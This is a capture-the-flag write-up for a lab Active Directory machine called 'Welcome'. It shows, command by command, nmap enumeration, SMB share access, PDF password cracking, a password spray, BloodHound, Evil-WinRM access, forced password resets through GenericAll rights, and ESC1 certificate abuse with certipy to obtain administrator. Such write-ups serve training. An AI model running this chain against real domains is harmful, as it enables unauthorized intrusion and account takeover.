# 🟢 Welcome

### <mark style="color:red;">Challenge</mark>

<figure><img src="../../../.gitbook/assets/image (318).png" alt=""><figcaption></figcaption></figure>

we are given creds this time

***

***

### <mark style="color:$success;">Network Scanning and Enumeration</mark>

#### <mark style="color:yellow;">1. Nmap scanning</mark>

```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-22 05:06 -0500
Stats: 0:01:25 elapsed; 0 hosts completed (1 up), 1 undergoing Script Scan
NSE Timing: About 99.95% done; ETC: 05:07 (0:00:00 remaining)
Nmap scan report for 10.1.41.3
Host is up (0.24s latency).
Not shown: 986 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-22 10:06:45Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-22T10:08:19+00:00; +3s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-22T10:08:19+00:00; +3s from scanner time.
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-22T10:08:19+00:00; +3s from scanner time.
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
3269/tcp open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: WELCOME.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.WELCOME.local
| Not valid before: 2026-12-07T19:06:24
|_Not valid after:  2027-12-07T19:06:24
|_ssl-date: 2026-12-22T10:08:19+00:00; +3s from scanner time.
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: WELCOME
|   NetBIOS_Domain_Name: WELCOME
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: WELCOME.local
|   DNS_Computer_Name: DC01.WELCOME.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-22T10:07:40+00:00
| ssl-cert: Subject: commonName=DC01.WELCOME.local
| Not valid before: 2026-12-06T19:15:23
|_Not valid after:  2027-06-07T19:15:23
|_ssl-date: 2026-12-22T10:08:19+00:00; +3s from scanner time.
5357/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Service Unavailable
|_http-server-header: Microsoft-HTTPAPI/2.0
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Timing level 5 (Insane) used
No OS matches for host
Network Distance: 3 hops
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-22T10:07:43
|_  start_date: N/A
|_clock-skew: mean: 2s, deviation: 0s, median: 2s
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 53/tcp)
HOP RTT       ADDRESS
1   242.89 ms 10.200.0.1
2   ...
3   243.24 ms 10.1.41.3

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 115.16 seconds
```

***

#### <mark style="color:yellow;">2. ADCS Enumeration</mark>

<figure><img src="../../../.gitbook/assets/image (319).png" alt=""><figcaption></figcaption></figure>

Nothing in here

***

#### <mark style="color:yellow;">3. SMB enumeration</mark>

<figure><img src="../../../.gitbook/assets/image (320).png" alt=""><figcaption></figcaption></figure>

```
nxc smb 10.1.41.3 -u 'e.hills' -p 'Il0vemyj0b2025!' --shares
```

got read access on `Human Resources` share

<figure><img src="../../../.gitbook/assets/image (321).png" alt=""><figcaption></figcaption></figure>

***

#### <mark style="color:yellow;">4. File Enumeration</mark>

<figure><img src="../../../.gitbook/assets/image (322).png" alt=""><figcaption></figcaption></figure>

enumerated all the file and i got password prompt for one of the file

***

#### <mark style="color:yellow;">5. Using pdf2john to get hash and crack it</mark>

```
pdf2john Welcome\ Start\ Guide.pdf > hash.txt
```

password: `humanresources`

<figure><img src="../../../.gitbook/assets/image (323).png" alt=""><figcaption></figcaption></figure>

got another password `Welcome2025!@`

we have 3 passwords in total and 3 username including `hr` and `helpdesk`

***

#### <mark style="color:yellow;">6. Enumerate SMB for more usernames</mark>

```
nxc smb 10.1.41.3 -u 'e.hills' -p 'Il0vemyj0b2025!' --users --users-export users.txt
```

<figure><img src="../../../.gitbook/assets/image (324).png" alt=""><figcaption></figcaption></figure>

***

#### <mark style="color:yellow;">7. password spray on multiple user and password list</mark>

```
nxc smb 10.1.41.3 -u users.txt -p password.txt --continue-on-success
```

<figure><img src="../../../.gitbook/assets/image (325).png" alt=""><figcaption></figcaption></figure>

got 2 hit so we will focus on `a.harris` as `e.hills` was a given creds

`a.harris`

`Welcome2025!@`

***

#### <mark style="color:yellow;">8. Bloodhound</mark>

```
bloodhound-python -d WELCOME.LOCAL -dc DC01.WELCOME.LOCAL -u 'e.hills' -p 'Il0vemyj0b2025!' -c All -ns 10.1.41.3 -no-pass --zip -v
```

<figure><img src="../../../.gitbook/assets/image (326).png" alt=""><figcaption></figcaption></figure>

we can use Evil Win-RM

<figure><img src="../../../.gitbook/assets/image (327).png" alt=""><figcaption></figcaption></figure>

***

### <mark style="color:$success;">Initial access and privilege escalation</mark>

#### <mark style="color:yellow;">1. Evil Win-RM</mark>

```
evil-winrm -i 10.1.41.3 -u 'a.harris' -p 'Welcome2025!@'
```

<figure><img src="../../../.gitbook/assets/image (328).png" alt=""><figcaption></figcaption></figure>

***

#### <mark style="color:yellow;">2. Generic All</mark>

as seen in bloodhound we have `generic-all` on `I.PARK` so we will go with `force change password`

```
net rpc password "I.PARK" 'newP@ssword2023' -U "WELCOME.LOCAL"/'a.harris'%'Welcome2025!@' -S "DC01.WELCOME.LOCAL"
```

verifying if it worked or not:

<figure><img src="../../../.gitbook/assets/image (329).png" alt=""><figcaption></figcaption></figure>

it worked

***

#### <mark style="color:yellow;">3. Back to bloodhound</mark>

<figure><img src="../../../.gitbook/assets/image (330).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (331).png" alt=""><figcaption></figcaption></figure>

so `I.PARK` -> `SVC_CA` -> then see if there's any vulnerability in certificates&#x20;

***

#### <mark style="color:yellow;">4. force change password</mark>

```
net rpc password "svc_ca" 'newP@ssword2022' -U "WELCOME.LOCAL"/'I.PARK'%'newP@ssword2023' -S "DC01.WELCOME.LOCAL"
```

verify

<figure><img src="../../../.gitbook/assets/image (332).png" alt=""><figcaption></figcaption></figure>

***

#### <mark style="color:yellow;">5. Certipy and ESC1</mark>

```
certipy-ad find -u svc_ca@WELCOME.local -p 'newP@ssword2022' -dc-ip 10.1.41.3 -vulnerable -debug
```

<figure><img src="../../../.gitbook/assets/image (335).png" alt=""><figcaption></figcaption></figure>

```
certipy-ad req -u "svc_ca@welcome.local" -p 'newP@ssword2022' -dc-ip "10.1.41.3" -target "DC01.welcome.local" -ca 'WELCOME-CA' -template 'Welcome-Template' -upn 'administrator@welcome.local' -dns 10.1.41.3 -debug
```

<figure><img src="../../../.gitbook/assets/image (336).png" alt=""><figcaption></figcaption></figure>

```
certipy-ad auth -pfx administrator_10.pfx -dc-ip 10.1.41.3
```

<figure><img src="../../../.gitbook/assets/image (337).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (338).png" alt=""><figcaption></figcaption></figure>

done

<figure><img src="../../../.gitbook/assets/image (339).png" alt=""><figcaption></figcaption></figure>
